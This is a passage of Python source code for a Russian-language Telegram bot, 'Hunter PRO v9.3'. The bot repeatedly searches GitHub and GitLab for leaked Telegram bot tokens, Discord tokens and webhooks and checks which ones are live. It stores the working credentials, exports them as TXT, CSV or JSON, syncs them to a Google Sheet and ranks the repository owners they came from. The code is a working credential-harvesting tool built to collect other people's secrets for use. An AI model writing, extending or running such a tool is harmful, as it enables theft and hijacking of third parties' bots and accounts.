    bot.answer_callback_query(call.id, "Проверяю таблицу...")

    def _worker():
        res_html = test_google_sheets_connection()
        if chat_id:
            bot.send_message(chat_id, res_html, parse_mode="HTML")

    threading.Thread(target=_worker, name="SheetsBtnTest", daemon=True).start()


@bot.callback_query_handler(func=lambda call: call.data.startswith("limit_"))
def callback_settings(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    try:
        limit = int(call.data.split("_", 1)[1])
    except ValueError:
        bot.answer_callback_query(call.id, "Некорректное значение")
        return

    with state_lock:
        search_state["limit_live"] = limit

    bot.answer_callback_query(call.id, "Лимит обновлён!")
    label = "Без лимита" if limit >= 999 else str(limit)
    if call.message:
        try:
            bot.edit_message_text(
                chat_id=call.message.chat.id,
                message_id=call.message.message_id,
                text=f"✅ <b>Новый лимит:</b> <code>{html.escape(label)}</code>",
                parse_mode="HTML",
            )
        except Exception:
            pass


@bot.message_handler(func=lambda m: m.text == "🛑 Остановить")
def stop_command(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id):
        return

    with state_lock:
        search_state["stop_requested"] = True
        search_state["status_text"] = "Остановка..."
    add_log("⏹️ Команда остановки из меню бота")
    bot.send_message(message.chat.id, "⏹️ Команда остановки принята.")


# --- БАЗА И ЭКСПОРТ ---
@bot.message_handler(func=lambda m: m.text == "🗂 База и Экспорт")
def show_db_menu(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id):
        return

    live_tokens = load_live_tokens()
    seen_count = len(load_seen_tokens())

    markup = types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        types.InlineKeyboardButton("Все", callback_data="db_all"),
        types.InlineKeyboardButton("Telegram", callback_data="db_tg"),
        types.InlineKeyboardButton("Discord", callback_data="db_dc"),
        types.InlineKeyboardButton("Скам / WH", callback_data="db_scam"),
        types.InlineKeyboardButton("📄 Экспорт .TXT", callback_data="export_txt"),
        types.InlineKeyboardButton("📊 Экспорт .CSV", callback_data="export_csv"),
        types.InlineKeyboardButton("🧾 Экспорт .JSON", callback_data="export_json"),
        types.InlineKeyboardButton("☁️ Синхр. в Таблицу", callback_data="sync_all_sheets"),
        types.InlineKeyboardButton("🧹 Сброс seen-кэша", callback_data="clear_seen"),
    )
    bot.send_message(
        message.chat.id,
        f"🗂 <b>База находок:</b> <code>{len(live_tokens)}</code> | "
        f"<b>В кэше проверенных:</b> <code>{seen_count}</code>\n"
        "Выбери фильтр или формат выгрузки:",
        reply_markup=markup,
        parse_mode="HTML",
    )


@bot.callback_query_handler(func=lambda call: call.data == "sync_all_sheets")
def cb_sync_all_sheets(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    live_tokens = load_live_tokens()
    if not live_tokens:
        bot.answer_callback_query(call.id, "Локальная база пуста.", show_alert=True)
        return

    bot.answer_callback_query(call.id, f"Выгружаю {len(live_tokens)} записей...")

    def _worker():
        ws = get_google_worksheet(force_reconnect=True)
        if ws is None:
            if chat_id:
                bot.send_message(
                    chat_id,
                    f"❌ <b>Не удалось подключиться к Таблице:</b>\n<code>{html.escape(_sheets_last_error)}</code>",
                    parse_mode="HTML",
                )
            return

        try:
            existing_col = ws.col_values(4)
            existing_set = set(existing_col)
            rows_to_add = []
            for item in live_tokens:
                tok = str(item.get("token", ""))
                if tok and tok not in existing_set:
                    rows_to_add.append([
                        str(item.get("found_at") or kyiv_time_str("%Y-%m-%d %H:%M:%S")),
                        str(item.get("type", "")),
                        str(item.get("bot", "")),
                        tok,
                        str(item.get("url", "")),
                        "Да" if item.get("scam") else "Нет",
                    ])
            if rows_to_add:
                ws.append_rows(rows_to_add, value_input_option="USER_ENTERED")
            if chat_id:
                bot.send_message(
                    chat_id,
                    f"☁️ <b>Синхронизация завершена!</b>\nДобавлено новых строк в Google Таблицу: <code>{len(rows_to_add)}</code>",
                    parse_mode="HTML",
                )
        except Exception as exc:
            if chat_id:
                bot.send_message(
                    chat_id,
                    f"❌ <b>Ошибка при выгрузке:</b>\n<code>{html.escape(str(exc))}</code>",
                    parse_mode="HTML",
                )

    threading.Thread(target=_worker, name="SheetsSyncAll", daemon=True).start()


@bot.callback_query_handler(func=lambda call: call.data.startswith("db_"))
def cb_show_db(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    live_tokens = load_live_tokens()
    if not live_tokens:
        bot.answer_callback_query(call.id, "База пуста!")
        return

    filter_type = call.data.split("_", 1)[1]
    filtered = []

    for item in live_tokens:
        p_type = item.get("type", "")
        is_scam = bool(item.get("scam"))
        if filter_type == "all":
            filtered.append(item)
        elif filter_type == "tg" and p_type == "Telegram":
            filtered.append(item)
        elif filter_type == "dc" and p_type == "Discord":
            filtered.append(item)
        elif filter_type == "scam" and (is_scam or p_type == "Webhook"):
            filtered.append(item)

    if not filtered:
        bot.answer_callback_query(call.id, "По этому фильтру записей нет.")
        return

    bot.answer_callback_query(call.id, f"Найдено записей: {len(filtered)}")
    lines = [f"🗂 <b>База ({html.escape(filter_type)}) — последние {min(len(filtered), 15)}:</b>\n"]
    for item in filtered[-15:]:
        scam_icon = "⚠️" if (item.get("scam") or item.get("type") == "Webhook") else "✅"
        plat = html.escape(str(item.get("type", "TG"))[:3].upper())
        tok = html.escape(str(item.get("token", "")))
        bot_name = html.escape(str(item.get("bot", "")))
        lines.append(f"{scam_icon} <b>[{plat}]</b> {bot_name}\n<code>{tok}</code>")

    if chat_id:
        bot.send_message(
            chat_id,
            "\n".join(lines),
            parse_mode="HTML",
            disable_web_page_preview=True,
        )


@bot.callback_query_handler(
    func=lambda call: call.data in ("export_txt", "export_csv", "export_json")
)
def cb_export_db(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    live_tokens = load_live_tokens()
    if not live_tokens:
        bot.answer_callback_query(call.id, "База пуста, нечего экспортировать.")
        return

    stamp = kyiv_time_str("%Y%m%d_%H%M%S")
    fmt = call.data.split("_", 1)[1]

    if fmt == "txt":
        text_buf = io.StringIO()
        for item in live_tokens:
            text_buf.write(
                f"[{item.get('type', 'TG')}] "
                f"@{item.get('bot', 'unknown')} | "
                f"{item.get('token', '')} | "
                f"{item.get('url', '')} | "
                f"scam={item.get('scam', False)}\n"
            )
        raw_bytes = text_buf.getvalue().encode("utf-8")
        filename = f"live_tokens_{stamp}.txt"
    elif fmt == "csv":
        csv_buf = io.StringIO()
        writer = csv.writer(csv_buf)
        writer.writerow(["found_at", "type", "bot", "token", "repo", "url", "scam"])
        for item in live_tokens:
            writer.writerow([
                item.get("found_at", ""),
                item.get("type", ""),
                item.get("bot", ""),
                item.get("token", ""),
                item.get("repo", ""),
                item.get("url", ""),
                bool(item.get("scam", False)),
            ])
        raw_bytes = csv_buf.getvalue().encode("utf-8-sig")
        filename = f"live_tokens_{stamp}.csv"
    else:
        raw_bytes = json.dumps(live_tokens, ensure_ascii=False, indent=2).encode("utf-8")
        filename = f"live_tokens_{stamp}.json"

    bot.answer_callback_query(call.id, f"Выгружаю {fmt.upper()}...")
    out_stream = io.BytesIO(raw_bytes)
    out_stream.seek(0)
    if chat_id:
        bot.send_document(chat_id, out_stream, visible_file_name=filename)


@bot.callback_query_handler(func=lambda call: call.data == "clear_seen")
def cb_clear_seen(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    clear_seen_tokens()
    add_log("🧹 Кэш seen_tokens.txt очищен пользователем")
    bot.answer_callback_query(call.id, "Кэш проверенных токенов очищен!")


@bot.callback_query_handler(func=lambda call: call.data == "show_chart")
def cb_show_chart(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    bot.answer_callback_query(call.id, "Строю график...")
    buf = generate_stats_chart()
    if chat_id:
        bot.send_photo(chat_id, buf, caption="📊 Статистика поиска")


@bot.callback_query_handler(func=lambda call: call.data == "show_top5")
def cb_show_top5(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    live_tokens = load_live_tokens()
    if not live_tokens:
        bot.answer_callback_query(call.id, "База пока пуста.")
        return

    bot.answer_callback_query(call.id, "Собираю топ...")
    owners = []
    for item in live_tokens:
        repo = str(item.get("repo", ""))
        if "/" in repo:
            owners.append(repo.split("/", 1)[0])
        elif repo:
            owners.append(repo)

    top = Counter(owners).most_common(5)
    lines = ["🏆 <b>Топ-5 источников по находкам:</b>\n"]
    for idx, (owner, count) in enumerate(top, 1):
        safe_owner = html.escape(owner)
        if owner.startswith("gitlab/") or owner == "manual":
            lines.append(f"{idx}. <code>{safe_owner}</code> — <b>{count}</b>")
        else:
            lines.append(
                f"{idx}. <a href='https://github.com/{urllib.parse.quote(owner)}'>{safe_owner}</a> — <b>{count}</b>"
            )

    if chat_id:
        bot.send_message(
            chat_id,
            "\n".join(lines),
            parse_mode="HTML",
            disable_web_page_preview=True,
        )


@bot.callback_query_handler(func=lambda call: call.data == "stop_search_btn")
def cb_stop_search(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    with state_lock:
        search_state["stop_requested"] = True
        search_state["status_text"] = "Остановка..."
    add_log("⏹️ Нажата инлайн-кнопка Стоп")
    bot.answer_callback_query(call.id, "Останавливаю поиск...")


@bot.callback_query_handler(func=lambda call: call.data == "force_update")
def cb_force_update(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    bot.answer_callback_query(call.id, "Обновлено")
    if call.message and chat_id:
        with state_lock:
            search_state["_ui_msg_id"] = call.message.message_id
            search_state["_last_ui_rendered_text"] = ""
        update_progress_message(chat_id, call.message.message_id)


@bot.message_handler(
    func=lambda m: bool(m.text) and not m.text.startswith("/") and m.text not in {
        "🚀 Начать поиск",
        "🛑 Остановить",
        "🎯 Охота",
        "🧪 Проверка токена",
        "🎛 Фильтр сессии",
        "⚙️ Настройки",
        "🗂 База и Экспорт",
    }
)
def handle_manual_target_text(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id) or user_id is None:
        return

    now_ts = time.time()
    should_check = False
    with state_lock:
        exp = awaiting_manual_check.get(user_id)
        if exp is not None:
            del awaiting_manual_check[user_id]
            if now_ts <= exp:
                should_check = True

    if should_check and message.text:
        _run_manual_check_and_reply(message.chat.id, message.text)


# =====================================================================
# 12. ЦИКЛ ПОИСКА, ФИЛЬТРАЦИЯ НА ЛЕТУ И СВОДНЫЙ ОТЧЁТ
# =====================================================================
@bot.message_handler(func=lambda m: m.text == "🚀 Начать поиск")
def start_search_command(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id):
        return

    msg = bot.send_message(
        message.chat.id,
        "⏳ <b>Инициализация сканера...</b>",
        parse_mode="HTML",
    )

    with state_lock:
        if search_state["is_searching"]:
            bot.edit_message_text(
                chat_id=message.chat.id,
                message_id=msg.message_id,
                text="⚠️ Поиск уже запущен! Карточка статуса перепривязана к этому сообщению.",
                parse_mode="HTML",
            )
            search_state["_ui_msg_id"] = msg.message_id
            search_state["_ui_edit_failures"] = 0
            search_state["_last_ui_rendered_text"] = ""
            return

        search_state.update({
            "is_searching": True,
            "stop_requested": False,
            "found_live_current": 0,
            "skipped_by_filter": 0,
            "checked_tokens": 0,
            "dead_tokens": 0,
            "scam_tokens": 0,
            "tg_found": 0,
            "dc_found": 0,
            "wh_found": 0,
            "start_time": time.time(),
            "current_query": "Подготовка запроса...",
            "status_text": "Запуск...",
            "logs": [],
            "phrase": "Инициализация сканера...",
            "_ui_msg_id": msg.message_id,
            "_ui_edit_failures": 0,
            "_last_ui_rendered_text": "",
        })

    add_log("🚀 Старт поисковой сессии")
    trace(f"Запуск поиска в chat_id={message.chat.id}, msg_id={msg.message_id}")

    if _extract_spreadsheet_id(SPREADSHEET_ID) and (GOOGLE_CREDS_B64 or GOOGLE_CREDS_JSON_RAW):
        threading.Thread(target=get_google_worksheet, name="SheetsInit", daemon=True).start()

    threading.Thread(
        target=live_ui_updater,
        args=(message.chat.id, msg.message_id),
        name="LiveUI",
        daemon=True,
    ).start()
    threading.Thread(
        target=run_search_task,
        args=(message.chat.id, msg.message_id),
        name="SearchLoop",
        daemon=True,
    ).start()


def live_ui_updater(chat_id: int, msg_id: int) -> None:
    spinner_idx = 0
    first_tick = True
    while True:
        with state_lock:
            active = search_state["is_searching"] and not search_state["stop_requested"]
            current_msg_id = search_state.get("_ui_msg_id") or msg_id
            if active:
                search_state["phrase"] = random.choice(HACKER_PHRASES)
        if not active:
            break

        update_progress_message(chat_id, current_msg_id, spinner_idx)
        spinner_idx += 1
        if first_tick:
            first_tick = False
            _sleep_respecting_stop(1.5)
        else:
            _sleep_respecting_stop(5.0)


def update_progress_message(chat_id: int, msg_id: int, spinner_idx: int = 0) -> None:
    snap = get_state_snapshot()
    spinner = SPINNERS[spinner_idx % len(SPINNERS)]

    logs_raw = "\n".join(snap["logs"]) if snap["logs"] else "> Ожидание событий..."
    safe_logs = html.escape(logs_raw)
    safe_query = html.escape(str(snap["current_query"]))[:220]
    safe_phrase = html.escape(str(snap["phrase"]))
    safe_status = html.escape(str(snap["status_text"]))
    safe_filter = html.escape(FILTER_MODES.get(snap["filter_mode"], snap["filter_mode"]))
    safe_hunt = html.escape(HUNT_MODES.get(snap["hunt_mode"], snap["hunt_mode"]))

    limit_str = "∞" if snap["limit_live"] >= 999 else str(snap["limit_live"])

    text = (
        f"{spinner} <b>Кибер-поиск запущен...</b>\n\n"
        f"⏱ Время: <code>{html.escape(snap['time'])}</code> | "
        f"🔍 Проверено: <code>{snap['checked_tokens']}</code>\n"
        f"🟢 Живых: <code>{snap['found_live_current']} / {limit_str}</code> | "
        f"⚠️ Скам: <code>{snap['scam_tokens']}</code>\n"
        f"🎯 Охота: <code>{safe_hunt}</code> | 🎛 Фильтр: <code>{safe_filter}</code> (пропущено: <code>{snap['skipped_by_filter']}</code>)\n"
        f"📌 Статус: <code>{safe_status}</code>\n\n"
        f"📡 Запрос: <code>{safe_query}</code>\n\n"
        f"📟 <b>Консоль событий ({MAX_LOG_LINES} строк):</b>\n"
        f"<pre>{safe_logs}</pre>\n"
        f"⚙️ <i>{safe_phrase}</i>"
    )

    with state_lock:
        target_msg_id = search_state.get("_ui_msg_id") or msg_id
        if text == search_state.get("_last_ui_rendered_text"):
            return

    try:
        bot.edit_message_text(
            chat_id=chat_id,
            message_id=target_msg_id,
            text=text,
            parse_mode="HTML",
            reply_markup=get_progress_buttons(),
        )
        with state_lock:
            search_state["_last_ui_rendered_text"] = text
            search_state["_ui_edit_failures"] = 0
    except Exception as e:
        err_full = str(e)
        if "message is not modified" in err_full.lower():
            with state_lock:
                search_state["_last_ui_rendered_text"] = text
            return

        trace(f"edit_message_text error: {err_full[:160]}")
        with state_lock:
            fails = search_state.get("_ui_edit_failures", 0) + 1
            search_state["_ui_edit_failures"] = fails

        # Если сообщение не редактируется 3 раза подряд (удалено, устарело или сбой), переотправляем новое
        if fails >= 3:
            try:
                new_msg = bot.send_message(
                    chat_id=chat_id,
                    text=text,
                    parse_mode="HTML",
                    reply_markup=get_progress_buttons(),
                )
                with state_lock:
                    search_state["_ui_msg_id"] = new_msg.message_id
                    search_state["_ui_edit_failures"] = 0
                    search_state["_last_ui_rendered_text"] = text
                trace(f"Карточка статуса пересоздана: new_msg_id={new_msg.message_id}")
            except Exception as send_e:
                trace(f"Не удалось пересоздать карточку статуса: {str(send_e)[:120]}")


def _matches_session_filter(f_type: str, is_scam: bool, filter_mode: str) -> bool:
    if filter_mode == "no_scam":
        return (not is_scam) and (f_type != "Webhook")
    if filter_mode == "tg_only":
        return f_type == "Telegram"
    return True


def process_single_finding(finding: Dict[str, str], chat_id: int) -> None:
    with state_lock:
        if search_state["stop_requested"] or search_state["found_live_current"] >= search_state["limit_live"]:
            return

    f_type = finding.get("type", "")
    token = finding.get("token", "")
    repo = finding.get("repo", "unknown")
    url = finding.get("url", "")

    add_log(f"🔎 Проверяю {f_type} из {repo}...")

    is_live = False
    bot_name: Optional[str] = None
    is_scam = False
    dossier = ""
    err_reason: Optional[str] = None

    try:
        is_live, bot_name, is_scam, dossier, err_reason = check_finding_direct(f_type, token)
    except Exception as exc:
        traceback.print_exc()
        err_reason = f"сбой:{str(exc)[:18]}"

    with state_lock:
        search_state["checked_tokens"] += 1
        checked_now = search_state["checked_tokens"]
        if not is_live:
            search_state["dead_tokens"] += 1
            suffix = f" ({err_reason})" if err_reason else ""
            add_log(f"❌ #{checked_now} Мёртвый {f_type} [{repo[:24]}]{suffix}")
            return

        if search_state["found_live_current"] >= search_state["limit_live"]:
            return

        cur_filter = search_state["filter_mode"]
        if not _matches_session_filter(f_type, is_scam, cur_filter):
            search_state["skipped_by_filter"] += 1
            add_log(f"⏭️ #{checked_now} Пропущено фильтром [{cur_filter}]: {f_type}")
            return

        search_state["found_live_current"] += 1
        current_found = search_state["found_live_current"]
        current_limit = search_state["limit_live"]
        if is_scam:
            search_state["scam_tokens"] += 1
        if f_type == "Telegram":
            search_state["tg_found"] += 1
        elif f_type == "Discord":
            search_state["dc_found"] += 1
        elif f_type == "Webhook":
            search_state["wh_found"] += 1

    token_info = {
        "type": f_type,
        "token": token,
        "repo": repo,
        "url": url,
        "bot": bot_name or "Unknown",
        "scam": is_scam,
    }
    save_live_token(token_info)
    add_log(f"🟢 #{checked_now} БИНГО! {f_type}: {bot_name}")

    safe_type = html.escape(f_type)
    safe_bot = html.escape(str(bot_name or "Unknown"))
    safe_token = html.escape(token)
    safe_repo = html.escape(repo)
    safe_url = html.escape(url, quote=True)
    scam_badge = "⚠️ СКАМ / ПОДОЗРИТЕЛЬНО" if is_scam else "✅ НОРМ"
    limit_str = "∞" if current_limit >= 999 else str(current_limit)

    card_text = (
        f"🚨 <b>НАЙДЕН {safe_type}!</b> ({current_found}/{limit_str})\n\n"
        f"🤖 Имя / Цель: <b>{safe_bot}</b>\n"
        f"🏷 Статус: {scam_badge}\n"
        f"📦 Репозиторий: <code>{safe_repo}</code>\n"
        f"🔗 <a href='{safe_url}'>Открыть источник</a>\n"
        f"🔑 Ключ: <code>{safe_token}</code>\n\n"
        f"📄 <b>Досье:</b>\n{dossier}"
    )

    try:
        bot.send_message(
            chat_id,
            card_text,
            parse_mode="HTML",
            disable_web_page_preview=True,
        )
    except Exception as exc:
        add_log(f"⚠️ Не удалось отправить карточку в TG: {str(exc)[:35]}")


def _build_final_summary(snap: Dict[str, Any]) -> str:
    status_final = html.escape(str(snap["status_text"]))
    filter_final = html.escape(FILTER_MODES.get(snap["filter_mode"], snap["filter_mode"]))
    hunt_final = html.escape(HUNT_MODES.get(snap["hunt_mode"], snap["hunt_mode"]))
    elapsed_str = html.escape(snap["time"])
    total_db = len(load_live_tokens())

    return (
        f"🏁 <b>Поиск завершён — Сводный отчёт</b>\n\n"
        f"📌 Причина: <code>{status_final}</code>\n"
        f"⏱ Длительность: <code>{elapsed_str}</code>\n"
        f"🎯 Охота: <code>{hunt_final}</code>\n"
        f"🎛 Фильтр сессии: <code>{filter_final}</code>\n\n"
        f"🔍 Всего проверено: <code>{snap['checked_tokens']}</code>\n"
        f"🟢 Принято живых: <code>{snap['found_live_current']}</code>\n"
        f"   ├ Telegram: <code>{snap['tg_found']}</code>\n"
        f"   ├ Discord: <code>{snap['dc_found']}</code>\n"
        f"   └ Webhooks: <code>{snap['wh_found']}</code>\n"
        f"⚠️ Подозрительных / Скам: <code>{snap['scam_tokens']}</code>\n"
        f"❌ Мёртвых: <code>{snap['dead_tokens']}</code>\n"
        f"⏭️ Пропущено фильтром: <code>{snap['skipped_by_filter']}</code>\n\n"
        f"🗂 Всего записей в базе: <code>{total_db}</code>"
    )


def run_search_task(chat_id: int, msg_id: int) -> None:
    cycle_num = 0
    trace("SearchLoop запущен")
    try:
        while True:
            cycle_num += 1
            trace(f"=== Начало цикла #{cycle_num} ===")
            try:
                with state_lock:
                    if search_state["stop_requested"]:
                        search_state["status_text"] = "Остановлено пользователем"
                        break
                    if search_state["found_live_current"] >= search_state["limit_live"]:
                        search_state["status_text"] = "Лимит находок достигнут"
                        break
                    search_state["status_text"] = f"Поиск в репозиториях (цикл #{cycle_num})..."

                raw_findings, code = search_github_dynamic()
                trace(f"Цикл #{cycle_num}: GitHub code={code}, кандидатов={len(raw_findings)}")
                if code == 401:
                    break

                with state_lock:
                    still_active = (
                        not search_state["stop_requested"]
                        and search_state["found_live_current"] < search_state["limit_live"]
                    )

                if still_active and random.random() < 0.35:
                    gl_items = search_gitlab()
                    trace(f"Цикл #{cycle_num}: GitLab кандидатов={len(gl_items)}")
                    raw_findings.extend(gl_items)

                if not raw_findings:
                    continue

                total_cands = len(raw_findings)
                set_status(f"Проверка кандидатов ({total_cands})...")
                for idx, item in enumerate(raw_findings, 1):
                    with state_lock:
                        if (
                            search_state["stop_requested"]
                            or search_state["found_live_current"] >= search_state["limit_live"]
                        ):
                            break
                        cur_ui_msg_id = search_state.get("_ui_msg_id") or msg_id
                    set_status(f"Проверка {idx}/{total_cands}...")
                    process_single_finding(item, chat_id)
                    update_progress_message(chat_id, cur_ui_msg_id)

                trace(f"=== Конец цикла #{cycle_num} ===")

            except Exception as loop_exc:
                traceback.print_exc()
                add_log(f"⚠️ Сбой итерации цикла #{cycle_num}: {str(loop_exc)[:35]}")
                _sleep_respecting_stop(3)

    finally:
        trace("SearchLoop завершает работу, формирую сводный отчёт")
        with state_lock:
            search_state["is_searching"] = False
            final_msg_id = search_state.get("_ui_msg_id") or msg_id
            if search_state["start_time"] is None:
                search_state["start_time"] = time.time()

        snap = get_state_snapshot()
        summary_text = _build_final_summary(snap)

        try:
            bot.edit_message_text(
                chat_id=chat_id,
                message_id=final_msg_id,
                text=summary_text,
                parse_mode="HTML",
                reply_markup=None,
            )
        except Exception as e:
            trace(f"Ошибка edit сводного отчёта: {e}")
            try:
                bot.send_message(chat_id, summary_text, parse_mode="HTML")
            except Exception as e2:
                trace(f"Ошибка send сводного отчёта: {e2}")


# =====================================================================
# 13. ЗАПУСК ПОЛЛИНГА БОТА (УСТОЙЧИВОСТЬ К 409 CONFLICT) И FLASK
# =====================================================================
def run_bot_polling() -> None:
    trace("BotPolling поток запущен")
    time.sleep(3)
    try:
        bot.remove_webhook()
    except Exception:
        pass

    conflict_streak = 0
    while True:
        try:
            trace("Запуск infinity_polling...")
            bot.infinity_polling(
                timeout=30,
                long_polling_timeout=25,
                skip_pending=True,
                logger_level=None,
            )
            conflict_streak = 0
        except apihelper.ApiTelegramException as api_err:
            err_str = str(api_err)
            if "409" in err_str or "Conflict" in err_str:
                conflict_streak += 1
                wait_time = min(5 * conflict_streak, 30)
                print(
                    f"[BOT] 409 Conflict (другой экземпляр бота ещё завершается). "
                    f"Повтор через {wait_time}с...",
                    flush=True,
                )
                time.sleep(wait_time)
            else:
                print(f"[BOT] Telegram API ошибка: {api_err}. Повтор через 5с...", flush=True)
                time.sleep(5)
        except Exception as exc:
            traceback.print_exc()
            print(f"[BOT] Неожиданная ошибка polling: {exc}. Повтор через 5с...", flush=True)
            time.sleep(5)


if __name__ == "__main__":
    try:
        faulthandler.enable(all_threads=True)
    except Exception:
        pass
    trace(f"Старт приложения Hunter PRO v9.3 (PID={os.getpid()})")
    if _extract_spreadsheet_id(SPREADSHEET_ID) and (GOOGLE_CREDS_B64 or GOOGLE_CREDS_JSON_RAW):
        threading.Thread(target=get_google_worksheet, name="SheetsStartup", daemon=True).start()

    threading.Thread(target=run_bot_polling, name="BotPolling", daemon=True).start()

    port = int(os.environ.get("PORT", "10000"))
    trace(f"Запуск Flask на порту {port}")
    app.run(host="0.0.0.0", port=port, debug=False, use_reloader=False)
